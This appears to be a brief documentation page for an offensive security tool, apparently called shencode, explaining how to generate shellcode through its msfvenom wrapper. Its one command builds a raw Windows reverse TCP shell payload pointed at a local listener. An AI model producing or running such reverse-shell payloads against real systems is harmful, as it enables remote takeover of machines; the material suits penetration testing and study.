# create shellcodes with msfvenom

## description

You can create your payloads with the [metasploit framework](https://github.com/rapid7/metasploit-framework). Please make sure your msf binary directory is included to `%PATH%`

## command

`python shencode.py msvenom --cmd="-p windows/shell_reverse_tcp LHOST=127.0.0.1 LPORT=4443 -f raw -o payload.bin"`

